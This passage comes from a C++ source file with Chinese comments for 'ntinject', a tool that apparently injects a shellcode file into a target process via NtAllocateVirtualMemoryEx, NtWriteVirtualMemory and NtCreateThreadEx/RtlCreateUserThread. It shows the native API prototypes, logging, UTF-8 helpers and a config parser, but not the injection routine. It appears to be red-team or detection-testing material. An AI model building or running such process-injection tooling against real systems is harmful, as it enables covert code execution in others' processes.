// 以下结构与 ntdll/phnt x64 布局一致（不用 winternl.h，以免与 SDK 声明冲突）。
// OBJECT_ATTRIBUTES 的 x64 布局（共 48 字节，字段偏移见卡头常量表）；本卡调用 NtCreateThreadEx 时固定传 nullptr，
// 保留结构体是为了让函数指针签名的参数类型与 ntdll 一致，避免用 void* 误传非空对象属性。
struct CskfObjAttrs { // OBJECT_ATTRIBUTES，x64 共 48 字节；本卡全传 nullptr
    ULONG Length; HANDLE RootDirectory; PVOID ObjectName; ULONG Attributes; PVOID SecurityDescriptor; PVOID SecurityQualityOfService;
};
// CLIENT_ID（16 字节）：RtlCreateUserThread 的可选输出，UniqueProcess 为目标 PID、UniqueThread 为新线程 TID；
// 本卡只把它当作输出缓冲，不参与后续判断。
struct CskfClientId { HANDLE UniqueProcess; HANDLE UniqueThread; }; // 16 字节
// PS_PROTECTION（4 字节）：ProcessProtectionInformation=0x3D 的返回结构；
// Level 低 3 位为 Type（0=无保护，非 0 即受保护/PPL），高 4 位为 Signer，最高位为 Protected。
struct CskfPsProtection { UCHAR Level; UCHAR Flags[3]; }; // ProcessProtectionInformation=0x3D 返回 4 字节
// ntdll 原生导出函数指针类型（Windows 10 1809+ / Windows 11 x64）：
// 统一用 NTAPI 声明以匹配原生原型；x64 下与默认调用约定等价，但保留以便与 phnt/SDK 原型对照。
// 各导出均通过 GetProcAddress 运行时解析，不静态链接导入表，因此不经过 kernel32 包装层。
// NtAllocateVirtualMemoryEx：7 参数（x64）。第 2、3 个参数是 in/out 指针；
// 第 6 个参数在 SDK 中为 PMEM_EXTENDED_PARAMETER（8 字节指针），此处写 PVOID 以摆脱 SDK 条件宏依赖，
// 本卡固定传 nullptr 与计数 0，表示普通私有保留/提交分配，不指定地址、NUMA 节点或大页属性。
using PfnAllocEx = NTSTATUS(NTAPI*)(HANDLE, PVOID*, PSIZE_T, ULONG, ULONG, PVOID, ULONG);
// NtWriteVirtualMemory：5 参数，第 5 个参数输出实际写入字节数；返回 NTSTATUS 而非 BOOL + GetLastError。
using PfnWriteVm = NTSTATUS(NTAPI*)(HANDLE, PVOID, PVOID, SIZE_T, PSIZE_T);
// NtProtectVirtualMemory：5 参数，BaseAddress/RegionSize 为 in/out，内核按页向上取整，旧保护写入 OldProtect。
using PfnProtectVm = NTSTATUS(NTAPI*)(HANDLE, PVOID*, PSIZE_T, ULONG, PULONG);
// NtCreateThreadEx：x64 为 11 参数，第 11 个 AttributeList 自 Windows 8 引入；
// 旧 10 参数原型或把第 8–10 个栈参数写成 4 字节 DWORD 会造成栈槽错位，
// 可能返回 STATUS_INVALID_PARAMETER（0xC000000D）或令目标崩溃，因此参数个数与宽度必须与系统一致。
using PfnCreateThreadEx = NTSTATUS(NTAPI*)(PHANDLE, ACCESS_MASK, const CskfObjAttrs*, HANDLE,
                                           PVOID, PVOID, ULONG, SIZE_T, SIZE_T, SIZE_T, PVOID);
// RtlCreateUserThread：10 参数；第 3 个参数是 1 字节 BOOLEAN CreateSuspended，不是 CreateFlags 位掩码；
// 第 4–8 个参数（栈零位、栈保留、栈提交、起始地址、起始参数）按 ULONG/SIZE_T/PVOID 宽度声明，避免 x64 栈参数错位。
using PfnRtlCreateUserThread = NTSTATUS(NTAPI*)(HANDLE, PVOID, BOOLEAN, ULONG, SIZE_T, SIZE_T,
                                                PVOID, PVOID, PHANDLE, CskfClientId*);
// NtResumeThread（2 参数，输出原挂起计数）与 NtTerminateThread（2 参数，线程句柄与退出状态）；
// 后者只在 --suspend 恢复失败时用于结束尚未执行的挂起线程，按非必需导出解析。
using PfnResumeThread = NTSTATUS(NTAPI*)(HANDLE, PULONG); using PfnTerminateThread = NTSTATUS(NTAPI*)(HANDLE, NTSTATUS);
// NtQueryInformationProcess：5 参数，本卡只用于 ProcessProtectionInformation=0x3D 读取 4 字节 PS_PROTECTION。
using PfnQueryInfoProcess = NTSTATUS(NTAPI*)(HANDLE, ULONG, PVOID, ULONG, PULONG);
// 线程创建挂起标志：NtCreateThreadEx 的第 7 个参数取 0x1，对应 RtlCreateUserThread 的 CreateSuspended=TRUE。
constexpr ULONG kSuspended = 0x00000001UL; // THREAD_CREATE_FLAGS_CREATE_SUSPENDED
// ProcessProtectionInformation 信息类（61 / 0x3D），输出 PS_PROTECTION。
constexpr ULONG kProtectInfo = 0x0000003DUL; // ProcessProtectionInformation
// 桩文件大小硬上限 16 MiB，下限 1 B，与 D02 的 <SHELLCODE_FILE> 约束一致。
constexpr SIZE_T kMaxPayload = 16ULL * 1024 * 1024; // D02: 1 B - 16 MiB
// 配置文件大小硬上限 1 MiB，与 D02 的 <CONFIG_FILE> 约束一致。
constexpr SIZE_T kMaxConfig = 1024 * 1024;          // D02: JSON <= 1 MiB
// 路径长度上限 260 个 UTF-8 字符，超出按 E_ARG 退出 1。
constexpr size_t kMaxPathChars = 260;

```
条件：见卡头前提；本段另需 Windows SDK 10.0.22621 的 `windows.h` 与 `wow64apiset.h`，并以 C++17 x64 模式编译（`sizeof(void*) == 8`）。
检测/噪声：无独立行为，随主流程（主入口与异常兜底）触发。

### 2. 字符串、UTF-8 与时间工具

本段实现日志与配置共用的纯函数：JSON 字符串转义、按 256 字节上限截断且不切断 UTF-8 字符、UTF-8 合法性校验与字符计数、UTF-8/UTF-16 路径转换、文件名 ASCII 化、十进制 uint32 解析和 RFC 3339 UTC 毫秒时间戳生成。它们只处理内存中的字符串与系统时间，不访问目标进程；转换失败返回空串或 false，由调用方按 `E_ARG`（1）、`E_VERIFY`（3）或 `E_JSON`（3）处理。

```cpp
// NtCreateThreadEx与RtlCreateUserThread.cpp 第 2/11 段：字符串、UTF-8 与时间工具
// ---------- 字符串、编码与时间工具 ----------
// jsonEscape：把任意字节串转义为可嵌入 JSON 双引号字符串的内容。
// 输入 s 为原始 UTF-8 字节串（日志消息可能含路径、错误名等）；输出转义后的字符串（不含首尾引号）。
// 处理 "、\、\b、\f、\n、\r、\t 与所有 <0x20 的控制字符（转为 \u00xx）；>=0x80 的 UTF-8 字节原样保留。
// 无失败分支；输入合法性由调用方保证（配置文本先经 isValidUtf8，日志消息来自程序内部常量）。
std::string jsonEscape(const std::string& s) {
// 逐字节扫描：先处理 JSON 必须转义的引号、反斜杠与常见控制字符，再兜底处理其余控制字符。
    std::string o; for (unsigned char c : s) {
// 常见转义用 switch 逐项映射；其余字节原样追加或按控制字符转 \u00xx，处理完继续下一字节。
        switch (c) {
            case '"': o += "\\\""; break; case '\\': o += "\\\\"; break;
            case '\b': o += "\\b"; break; case '\f': o += "\\f"; break;
            case '\n': o += "\\n"; break; case '\r': o += "\\r"; break;
            case '\t': o += "\\t"; break;
// 其余 <0x20 的不可见控制字符用 \u00xx 形式输出，保证日志行仍是合法 JSON。
            default:
                if (c < 0x20) { char b[8]; std::snprintf(b, sizeof(b), "\\u%04x", c); o += b; }
                else o += (char)c; // UTF-8 字节原样保留
        }
    }
// 返回不含引号的转义结果，调用方负责在外层拼接 JSON 字符串的引号。
    return o;
}
// truncateUtf8：把字符串截断到不超过 limit 字节，且不切断多字节 UTF-8 字符。
// 输入 s 为待截断字符串，limit 默认 256（D02 对 msg/err 的单行长度上限）；输出长度 <= limit 的前缀。
// 若 s 本身不超限则原样返回；否则从 limit 位置向前回退到 UTF-8 首字节（非 10xxxxxx 续字节）再截取。
// 无失败分支；不验证整串合法性，非法 UTF-8 由上游校验拦截。
std::string truncateUtf8(const std::string& s, size_t limit = 256) {
// 未超限直接返回；超限时 n 从 limit 起向左跳过所有续字节（10xxxxxx），保证不产生半个字符。
    if (s.size() <= limit) return s; size_t n = limit;
// 截取 [0, n) 前缀；n 可能为 0（limit 落在字符中间且前面无可取首字节），此时返回空串。
    while (n > 0 && ((unsigned char)s[n] & 0xC0) == 0x80) --n; return s.substr(0, n);
}
// isValidUtf8：严格校验字节串是否为合法 UTF-8（拒绝过长编码、代理区码点与 > U+10FFFF）。
// 输入 s 为待校验字节串；返回 true 表示整串合法，false 表示存在非法序列（调用方按 E_JSON/E_ARG 处理）。
// 逐字符由首字节确定续字节数，再校验每个续字节为 10xxxxxx，最后检查码点最短编码与 Unicode 范围。
bool isValidUtf8(const std::string& s) {
// 主循环：i 指向当前字符首字节，按首字节高位模式决定续字节个数 need 与码点初值 cp。
    size_t i = 0; while (i < s.size()) {
// ASCII（<0x80）单字节直接跳过；其余进入多字节判定。
        unsigned char c = (unsigned char)s[i]; if (c < 0x80) { ++i; continue; }
// 2/3/4 字节首字节分别提取低 5/4/3 位作为码点初值；其余模式（续字节开头或 0xF8+）立即判非法。
        size_t need = 0; uint32_t cp = 0; if ((c & 0xE0) == 0xC0) { need = 1; cp = c & 0x1F; }
        else if ((c & 0xF0) == 0xE0) { need = 2; cp = c & 0x0F; }
        else if ((c & 0xF8) == 0xF0) { need = 3; cp = c & 0x07; }
// 续字节不足或越界即非法；随后逐个读取续字节并检查 10xxxxxx 前缀，同时累积码点。
        else return false; if (i + need >= s.size()) return false;
        for (size_t k = 1; k <= need; ++k) {
            unsigned char d = (unsigned char)s[i + k]; if ((d & 0xC0) != 0x80) return false;
            cp = (cp << 6) | (d & 0x3F);
        }
// 拒绝过长编码（如 2 字节编码 <0x80）、代理区 U+D800..U+DFFF 与超出 U+10FFFF 的码点。
        if ((need == 1 && cp < 0x80) || (need == 2 && cp < 0x800) ||
            (need == 3 && cp < 0x10000) || cp > 0x10FFFF || (cp >= 0xD800 && cp <= 0xDFFF)) return false;
// 跳过本字符全部字节，继续检查下一个字符。
        i += need + 1;
    }
// 全部扫描完成且未发现非法序列，返回合法。
    return true;
}
// utf8CharCount：统计 UTF-8 字符串的字符（码点）数，用于把路径长度限制换算为 260 个字符。
// 输入 s 为字符串；输出字符数（每个非续字节 10xxxxxx 计 1）。
// 无失败分支；对非法 UTF-8 只按字节粗略计数，调用方须先用 isValidUtf8 校验。
size_t utf8CharCount(const std::string& s) {
// 续字节（高两位为 10）不计入字符数，其余字节都是某个字符的首字节。
    size_t n = 0; for (unsigned char c : s) if ((c & 0xC0) != 0x80) ++n;
    return n;
}
// utf8ToWide：把 UTF-8 字符串转换为 UTF-16 std::wstring，供 CreateFileW 等宽字符 API 使用。
// 输入 s 为 UTF-8 字节串；返回宽字符串，空输入或转换失败返回空串 L""（调用方据此判 E_ARG）。
// 使用 CP_UTF8 与 MB_ERR_INVALID_CHARS，遇非法 UTF-8 时 MultiByteToWideChar 失败并返回空串。
std::wstring utf8ToWide(const std::string& s) {
// 空串直接返回；先查询所需 UTF-16 代码单元数，失败（含非法 UTF-8）返回空串。
    if (s.empty()) return L""; int n = MultiByteToWideChar(CP_UTF8, MB_ERR_INVALID_CHARS, s.data(), (int)s.size(), nullptr, 0);
// 按查询到的长度分配缓冲；第二次转换必须写满 n 个代码单元，否则按失败返回空串。
    if (n <= 0) return L""; std::wstring w((size_t)n, L'\0');
    return (MultiByteToWideChar(CP_UTF8, MB_ERR_INVALID_CHARS, s.data(), (int)s.size(), &w[0], n) == n)
        ? w : L"";
}
// narrowAscii：从完整路径提取文件名并转成小写 ASCII，用于与系统关键映像名名单比对。
// 输入 path 为 QueryFullProcessImageNameW 返回的宽字符路径；输出小写文件名，非 ASCII 字符替换为 '?'。
// 无失败分支；找不到路径分隔符时把整串当作文件名，非 ASCII 名称无法命中名单（仅作护栏近似）。
std::string narrowAscii(const std::wstring& path) { // 只取文件名用于护栏名单比对
// 取最后一个反斜杠或斜杠之后的部分作为文件名；路径可能只含文件名。
    size_t pos = path.find_last_of(L"\\/"); std::wstring name = (pos == std::wstring::npos) ? path : path.substr(pos + 1);
// 仅保留 ASCII 字符并转小写；非 ASCII 字符写成 '?'，避免宽字符截断导致误匹配。
    std::string out; for (wchar_t wc : name) out += (wc < 0x80) ? (char)std::tolower((unsigned char)wc) : '?';
    return out;
}
// parseDecimalU32：把纯十进制字符串解析为 uint32_t，拒绝空串、符号、空白、非数字与超过 0xFFFFFFFF 的值。
// 输入 s 为命令行/环境变量/JSON 中的数字文本；输出 out 仅在返回 true 时写入结果。
// 返回 true 表示合法；false 表示格式非法或越界，调用方按来源分别返回 E_ARG（1）或 E_VERIFY（3）。
bool parseDecimalU32(const std::string& s, uint32_t& out) {
// 空串非法；用 uint64_t 累加以便检测溢出，避免 uint32_t 回绕后误判为合法。
    if (s.empty()) return false; uint64_t v = 0;
// 逐字符检查必须是 '0'..'9'，不接受正负号、空格或十六进制前缀。
    for (char c : s) {
// 累加十进制值；每步检查是否超过 uint32 上限，超限立即失败。
        if (c < '0' || c > '9') return false; v = v * 10 + (unsigned)(c - '0');
        if (v > 0xFFFFFFFFULL) return false;
    }
// 全部字符合法后写回结果并返回成功。
    out = (uint32_t)v; return true;
}
// utcNowIso：生成 RFC 3339 UTC 毫秒时间戳（形如 2026-12-22T08:00:00.123Z），用于每条 JSON 日志的 ts 字段。
// 无输入；输出定长字符串，带 Z 后缀，不使用本地时区，满足 D02 第 4 节对 ts 的要求。
// 依赖 GetSystemTimeAsFileTime 与 gmtime_s/gmtime_r；无失败分支，时间早于 1970 时按 0 处理。
std::string utcNowIso() {
// FILETIME 为自 1601-01-01 起的 100 ns 计数；转成 64 位整数便于与 Unix 纪元常量相减。
    FILETIME ft{}; GetSystemTimeAsFileTime(&ft); ULARGE_INTEGER u{}; u.LowPart = ft.dwLowDateTime; u.HighPart = ft.dwHighDateTime;
// 1601 到 1970 的 100 ns 间隔；减去后除以 10000 得到自 Unix 纪元起的毫秒数。
    constexpr uint64_t kEpoch = 116444736000000000ULL; // 1601 -> 1970，单位 100 ns
// 若系统时间早于 1970（异常时钟）则钳为 0，避免无符号下溢。
    long long ms100 = (u.QuadPart > kEpoch) ? (long long)((u.QuadPart - kEpoch) / 10000ULL) : 0;
// 拆出秒与毫秒；gmtime_s（MSVC）与 gmtime_r 均输出 UTC 分解时间。
    time_t sec = (time_t)(ms100 / 1000); struct tm tmv{};
#if defined(_MSC_VER)
    gmtime_s(&tmv, &sec);
#else
    gmtime_r(&sec, &tmv);
#endif
// 固定宽度拼接：年-月-日T时:分:秒.毫秒Z；毫秒取 ms100 % 1000，snprintf 保证 NUL 结尾并返回缓冲 b。
    char b[40]; std::snprintf(b, sizeof(b), "%04d-%02d-%02dT%02d:%02d:%02d.%03dZ",
                  tmv.tm_year + 1900, tmv.tm_mon + 1, tmv.tm_mday,
                  tmv.tm_hour, tmv.tm_min, tmv.tm_sec, (int)(ms100 % 1000)); return b;
}
```
条件：见卡头前提；本段只依赖标准库与 `MultiByteToWideChar`、`GetSystemTimeAsFileTime`、`gmtime_s`。
检测/噪声：无独立行为，随主流程（配置合并、日志与载荷读取）触发。

### 3. NTSTATUS 映射与 JSON Lines 日志

本段把 NTSTATUS 与 Win32 错误码翻译成可读短名，并按 D02 第 5 节映射到 0–4 退出码分类和 `E_*` 短码；`Logger::emit` 按级别过滤后向 `stderr` 写单行 JSON，固定 `component=ntinject`、`session_id`/`task_id` 为空串，可选 `err` 与 `bytes`，`fatal` 固定以 ERROR 级别记录并回传退出码。所有失败分支只返回分类码，不修改目标；日志经 `truncateUtf8` 限制 `msg` 与 `err` 长度。

```cpp
// NtCreateThreadEx与RtlCreateUserThread.cpp 第 3/11 段：NTSTATUS 映射与 JSON Lines 日志
// ntstatusName：把常见 NTSTATUS 值映射为符号名，供日志 err/msg 与失败原因使用。
// 输入 s 为原生导出返回的 NTSTATUS；输出静态字符串（未知值返回 "STATUS_UNKNOWN"）。
// 按无符号 32 位比较，覆盖 D02 与卡头常量表列出的成功、拒绝、参数、内存、保护与部分拷贝等状态。
const char* ntstatusName(NTSTATUS s) {
// 转成 uint32_t 比较，避免 LONG 负数符号扩展影响 case 匹配。
    switch ((uint32_t)s) {
        case 0x00000000U: return "STATUS_SUCCESS";
        case 0xC0000022U: return "STATUS_ACCESS_DENIED";
        case 0xC0000008U: return "STATUS_INVALID_HANDLE";
        case 0xC000000DU: return "STATUS_INVALID_PARAMETER";
        case 0xC0000017U: return "STATUS_NO_MEMORY";
        case 0xC0000018U: return "STATUS_CONFLICTING_ADDRESSES";
// 保护/终止/部分拷贝/缓冲不足/不支持等状态按卡头常量表补齐，供日志与失败分支对照。
        case 0xC0000045U: return "STATUS_INVALID_PAGE_PROTECTION";
        case 0xC000010AU: return "STATUS_PROCESS_IS_TERMINATING";
        case 0x8000000DU: return "STATUS_PARTIAL_COPY";
        case 0xC0000023U: return "STATUS_BUFFER_TOO_SMALL";
        case 0xC00000BBU: return "STATUS_NOT_SUPPORTED";
// 未列出的状态统一返回 STATUS_UNKNOWN，日志仍会同时打印十六进制原始值。
        default: return "STATUS_UNKNOWN";
    }
}
// winErrName：把常见 Win32 错误码映射为符号名，用于文件、进程与等待 API 的失败日志。
// 输入 e 为 GetLastError() 的 DWORD；输出静态字符串，未知值返回 "ERROR_UNKNOWN"。
// 只覆盖本卡实际区分处理的错误码，其余错误码在日志中仍有数值场景供排查。
const char* winErrName(DWORD e) {
// 逐一匹配本卡关注的错误码：文件/路径不存在、访问被拒、参数非法、内存不足、句柄无效。
    switch (e) {
        case ERROR_FILE_NOT_FOUND: return "ERROR_FILE_NOT_FOUND";
        case ERROR_PATH_NOT_FOUND: return "ERROR_PATH_NOT_FOUND";
        case ERROR_ACCESS_DENIED: return "ERROR_ACCESS_DENIED";
        case ERROR_INVALID_PARAMETER: return "ERROR_INVALID_PARAMETER";
// 内存不足与句柄无效单独列出；其余错误码走 default 返回 ERROR_UNKNOWN。
        case ERROR_NOT_ENOUGH_MEMORY: return "ERROR_NOT_ENOUGH_MEMORY";
        case ERROR_INVALID_HANDLE: return "ERROR_INVALID_HANDLE";
// 其他错误码不展开，统一归为 ERROR_UNKNOWN。
        default: return "ERROR_UNKNOWN";
    }
}
// rcFromNtStatus：把 NTSTATUS 映射为 D02 第 5 节的退出码分类（0–4）。
// 输入 s 为原生导出返回值；输出 0=成功、4=权限不足、3=校验/参数类、2=其他内核或内部错误。
// 映射规则：STATUS_ACCESS_DENIED -> 4；INVALID_PARAMETER/INVALID_PAGE_PROTECTION/PARTIAL_COPY/BUFFER_TOO_SMALL -> 3；
// 其余失败（如 NO_MEMORY、INVALID_HANDLE、CONFLICTING_ADDRESSES）-> 2；成功返回 0。
// 成功的 NTSTATUS（有符号 >= 0）直接归 0；失败按具体状态分类，避免把权限错误误报为内部错误。
int rcFromNtStatus(NTSTATUS s) {
// 失败状态逐项匹配：访问被拒归 4（E_PERM），参数/校验类归 3（E_VERIFY），其余归 2（E_INTERNAL）。
    if (NtOk(s)) return 0; switch ((uint32_t)s) {
        case 0xC0000022U: return 4;
        case 0xC000000DU: case 0xC0000045U: case 0x8000000DU: case 0xC0000023U: return 3;
        default: return 2;
    }
}
// rcFromWinError：把 Win32 错误码映射为退出码分类，用于 OpenProcess/文件打开与 IsWow64Process2 失败。
// 输入 e 为 GetLastError()；输出 4=访问被拒、1=参数或路径不存在、2=其他错误（E_INTERNAL）。
// 注意：文件不存在映射为 1 时，调用方（loadPayload）会改记为 E_NOT_FOUND，OpenProcess 的 INVALID_PARAMETER 记 E_ARG。
int rcFromWinError(DWORD e) {
// ERROR_ACCESS_DENIED 归 4；参数非法与文件/路径不存在归 1；其余（内存、句柄、未知）归 2。
    if (e == ERROR_ACCESS_DENIED) return 4;
    if (e == ERROR_INVALID_PARAMETER || e == ERROR_FILE_NOT_FOUND || e == ERROR_PATH_NOT_FOUND) return 1;
    return 2;
}
// shortCode：把退出码分类映射为 D02 第 5.2 节的短码，写入日志 err 字段前缀。
// 输入 rc 为 0–4；输出 E_OK/E_ARG/E_VERIFY/E_PERM，未知或 2 归 E_INTERNAL（超时等场景由调用点显式传 E_TIMEOUT）。
const char* shortCode(int rc) {
// 0/1/3/4 一一对应固定短码；2 与其他值统一写 E_INTERNAL。
    switch (rc) { case 0: return "E_OK"; case 1: return "E_ARG"; case 3: return "E_VERIFY";
                  case 4: return "E_PERM"; default: return "E_INTERNAL"; }
}

// ---------- D02 第 4 节：JSON Lines 日志（stderr） ----------
// levelFromName：把日志级别名称转换为内部序号（DEBUG=0、INFO=1、WARN=2、ERROR=3）。
// 输入 s 为配置中的级别字符串；输出 0–3，非法或未知名称返回 -1，由调用方按 E_ARG 退出 1。
// 大小写敏感，只接受 D02 规定的四个大写枚举值。
int levelFromName(const std::string& s) {
// 四个合法级别按数值递增，便于用 lvl < minLevel 过滤。
    if (s == "DEBUG") return 0; if (s == "INFO") return 1; if (s == "WARN") return 2; if (s == "ERROR") return 3;
    return -1;
}
// Logger：D02 第 4 节 JSON Lines 日志器，向 stderr 逐行输出完整 JSON 对象并立即 fflush。
// minLevel 为最低输出级别（默认 1=INFO），由配置合并结果重建；emit 低于该级别的日志直接丢弃。
// 固定字段：ts、level、component="ntinject"、event、session_id=""、task_id=""、rc、msg；
// 可选字段：err（非空时）、bytes（>=0 时）。msg/err 先截断到 256 字节再转义，防止超长或破坏 JSON。
struct Logger {
// 成员与构造函数：minLevel 默认 1（INFO），也可显式传入级别；仅保存过滤阈值，不分配资源、不写日志。
    int minLevel = 1; explicit Logger(int lvl = 1) : minLevel(lvl) {}
// emit：写出一条日志。输入 lvl 为级别序号，event 为事件名，rc 为结果码，msg 为消息；
// err 可选错误短码与原因，bytes 可选载荷字节数（默认 -1 表示不写该字段）。
// 无返回值，无失败分支（写 stderr 失败忽略，不影响主流程）。
    void emit(int lvl, const char* event, int rc, const std::string& msg,
              const std::string& err = "", long long bytes = -1) const {
// 级别名称表与过滤：低于 minLevel 的日志不生成、不输出，避免 --log-level ERROR 时产生低级别噪声。
        static const char* kNames[] = {"DEBUG", "INFO", "WARN", "ERROR"}; if (lvl < minLevel) return;
// 按固定顺序拼接 JSON 前缀：ts 用当前 UTC 毫秒时间，component 固定 ntinject，session_id/task_id 固定空串。
        std::string line = "{\"ts\":\"" + utcNowIso() + "\",\"level\":\"" + std::string(kNames[lvl]) +
            "\",\"component\":\"ntinject\",\"event\":\"" + event +
            "\",\"session_id\":\"\",\"task_id\":\"\",\"rc\":" + std::to_string(rc) +
            ",\"msg\":\"" + jsonEscape(truncateUtf8(msg)) + "\"";
// 可选 err 仅在非空时追加，并同样截断与转义，保证整行仍是合法 JSON。
        if (!err.empty()) line += ",\"err\":\"" + jsonEscape(truncateUtf8(err)) + "\"";
// 可选 bytes 仅在 >=0 时追加；行尾补右花括号与换行，保证每条日志独占一行（JSON Lines）。
        if (bytes >= 0) line += ",\"bytes\":" + std::to_string(bytes); line += "}\n";
// 写到 stderr 并立即刷新，避免程序异常退出时丢失最后几条日志；写失败不改变流程。
        std::fputs(line.c_str(), stderr); std::fflush(stderr);
    }
};
// fatal：以固定 ERROR 级别记录致命错误并回传退出码，供配置/导出解析等早期失败分支直接 return。
// 输入 log、rc（0–4 分类码）、msg、可选 err；输出即 rc，调用方以 return fatal(...) 形式退出。
// 无额外失败分支；不执行清理，此时尚未打开目标或分配远程内存。
int fatal(const Logger& log, int rc, const std::string& msg, const std::string& err = "") {
// 固定使用 ERROR（序号 3）写 fatal 事件，err 可带 E_ARG/E_VERIFY 等短码。
    log.emit(3, "fatal", rc, msg, err); // 固定 ERROR 级别
    return rc;
}

```
条件：见卡头前提；日志写 `stderr`，按 `--log-level`/`CSKF_LOG_LEVEL`/JSON `log_level` 过滤。
检测/噪声：日志为本程序自产记录，写到 `stderr`，含事件名、退出码与消息；不访问目标，不含桩内容与凭据。

### 4. 扁平 JSON 对象解析器

`JsonObject` 只接受扁平 UTF-8 JSON 对象（值为字符串、数字、`true`/`false`/`null`），拒绝空文件、UTF-8 BOM、非法 UTF-8、超过 1 MiB、重复键、嵌套对象/数组、`\u` 转义、尾随逗号与对象结束后的多余内容，失败原因写入 `err` 供调用方归入 `E_JSON`（3）。解析时只保留 `target_pid`、`shellcode_file`、`log_level` 三个已知字段，其余字段仅累加 `unknownCount` 供上层记一次 `config.unknown` 告警，不保留字段名与值。

```cpp
// NtCreateThreadEx与RtlCreateUserThread.cpp 第 4/11 段：扁平 JSON 对象解析器
// ---------- 最小扁平 JSON 对象解析器：严格 UTF-8/BOM/重复键/顶层对象/尾随内容 ----------
// JsonObject：最小扁平 JSON 对象解析器。
// 公开字段 fields 保存已知字段的键值对（值保持原始文本，数字/字符串均先按文本保存），
// unknownCount 统计未知字段数量（不保存键名与值，避免把配置内容写进日志）。
// get 按键查找已知字段；parse 解析整段文本，成功返回 true，失败返回 false 并在 err 写明原因。
class JsonObject {
public:
    std::vector<std::pair<std::string, std::string>> fields; int unknownCount = 0;
// get：在已解析的已知字段中查找键 k，找到时把原始值文本写入 v 并返回 true；
// 未找到返回 false，v 不变。已知字段最多 3 个（target_pid/shellcode_file/log_level），线性查找足够。
    bool get(const std::string& k, std::string& v) const {
        for (const auto& kv : fields) if (kv.first == k) { v = kv.second; return true; }
        return false;
    }
// parse：解析扁平 JSON 对象文本。输入 s 为完整配置文本，out 为解析结果，err 为失败原因；
// 返回 true 表示语法与约束全部通过，false 表示空文件、BOM、非法 UTF-8、超过 1 MiB、顶层非对象、
// 语法错误、重复键、嵌套值、尾随逗号或对象结束后有多余内容，调用方统一归 E_JSON（3）。
    static bool parse(const std::string& s, JsonObject& out, std::string& err) {
// 空文件直接拒绝，对应 D02 中配置为空的 E_JSON 分支。
        if (s.empty()) { err = "empty JSON"; return false; }
// 拒绝 UTF-8 BOM（EF BB BF），避免把 BOM 当作对象前的非法字符或导致首键解析失败。
        if (s.size() >= 3 && (unsigned char)s[0] == 0xEF && (unsigned char)s[1] == 0xBB &&
            (unsigned char)s[2] == 0xBF) { err = "UTF-8 BOM"; return false; }
// 先校验整串 UTF-8 合法性并限制 1 MiB 上限，后续解析可假定字节流合法且长度受控。
        if (!isValidUtf8(s) || s.size() > kMaxConfig) { err = "invalid UTF-8 or > 1 MiB"; return false; }
// 跳过前导空白后必须以左花括号开头，保证顶层是对象而不是数组、字符串或标量。
        size_t p = 0; ws(s, p); if (p >= s.size() || s[p] != '{') { err = "top-level not object"; return false; }
// 主循环：跳过左花括号后逐个读取“键:值”对，直到遇到右花括号；seen 记录已出现键名用于检测重复键。
// 循环内先解析字符串键与冒号，再解析标量值，随后检查重复键与已知字段名单。
        std::vector<std::string> seen; for (++p, ws(s, p); p < s.size() && s[p] != '}'; ws(s, p)) {
// 键必须是 JSON 字符串；解析失败直接返回 false（err 由 str 填写）。
            std::string k, v; if (!str(s, p, k, err)) return false;
// 键后必须有冒号，允许冒号前后有空白。
            ws(s, p); if (p >= s.size() || s[p] != ':') { err = "missing colon"; return false; }
// 值只接受标量（字符串/数字/true/false/null）；嵌套对象或数组由 scalar 返回失败。
            ++p; ws(s, p); if (!scalar(s, p, v, err)) return false;
// 重复键一律拒绝：同一字段出现两次时无法确定以哪个为准，按 E_JSON 处理。
            for (const auto& x : seen) if (x == k) { err = "duplicate key"; return false; }
// 已知字段只有 target_pid、shellcode_file、log_level 三个，保存到 fields；
// 其余字段只累加 unknownCount，不保留键名与值，满足“未知字段忽略且不打印值”的约定。
            seen.push_back(k); bool known = (k == "target_pid" || k == "shellcode_file" || k == "log_level");
            if (known) out.fields.emplace_back(k, v); else ++out.unknownCount; ws(s, p);
// 值后若已到文本末尾说明对象没有闭合，直接报未终止。
            if (p >= s.size()) { err = "unterminated object"; return false; }
// 值后只允许逗号或右花括号：逗号后必须还有下一个键，若紧跟右花括号则为尾随逗号；
// 其他字符说明缺少分隔符，按语法错误返回。
            if (s[p] == ',') { ++p; ws(s, p); if (p >= s.size() || s[p] == '}') { err = "trailing comma"; return false; }
            } else if (s[p] != '}') { err = "expected comma or brace"; return false; }
        }
// 循环结束时必须停在右花括号上，否则对象未闭合。
        if (p >= s.size() || s[p] != '}') { err = "unterminated object"; return false; }
// 闭合右花括号后只允许空白，若仍有非空白内容说明对象后有多余内容，拒绝。
        ws(s, ++p); if (p != s.size()) { err = "trailing content"; return false; }
// 所有约束通过，返回成功，fields 与 unknownCount 已填充。
        return true;
    }
private:
// ws：跳过 JSON 空白字符（空格、制表符、CR、LF），把位置 p 推进到下一个非空白字节。
// 输入 s 与引用 p；无返回值，p 可能到达 s.size()，调用方需自行检查边界。
    static void ws(const std::string& s, size_t& p) {
        while (p < s.size() && (s[p] == ' ' || s[p] == '\t' || s[p] == '\r' || s[p] == '\n')) ++p;
    }
// str：解析 JSON 字符串（从 s[p]==双引号开始），处理常见转义并拒绝未转义控制字符与 \u 转义。
// 输入 s、引用 p、输出 o 与失败原因 err；返回 true 表示解析到闭合引号且 p 指向引号之后。
// 失败分支：非引号开头、未转义 <0x20 控制字符、转义不完整、不支持的转义（含 \u）、字符串未闭合。
    static bool str(const std::string& s, size_t& p, std::string& o, std::string& err) {
// 必须以双引号开头；否则报告期望字符串。
        if (p >= s.size() || s[p] != '"') { err = "expected string"; return false; }
// 跳过起始引号并清空输出；逐字节读取直到遇到未转义的闭合引号。
        ++p; o.clear(); while (p < s.size()) {
            unsigned char c = (unsigned char)s[p]; if (c == '"') { ++p; return true; }
// JSON 不允许字符串内出现未转义的 0x00–0x1F 控制字符，直接拒绝。
            if (c < 0x20) { err = "unescaped control char"; return false; }
// 普通字节直接追加（UTF-8 多字节原样保留），继续下一个字节。
            if (c != '\\') { o += s[p++]; continue; }
// 遇到反斜杠进入转义处理；若反斜杠位于末尾则转义不完整。
            if (++p >= s.size()) { err = "unterminated escape"; return false; }
// 支持 JSON 规定的 8 种单字符转义：双引号、反斜杠、斜杠、退格、换页、换行、回车、制表符。
            switch (s[p++]) {
                case '"': o += '"'; break; case '\\': o += '\\'; break; case '/': o += '/'; break;
                case 'b': o += '\b'; break; case 'f': o += '\f'; break; case 'n': o += '\n'; break;
                case 'r': o += '\r'; break; case 't': o += '\t'; break;
// 其他转义（包括 \uXXXX）一律不支持，返回 false 由调用方归 E_JSON。
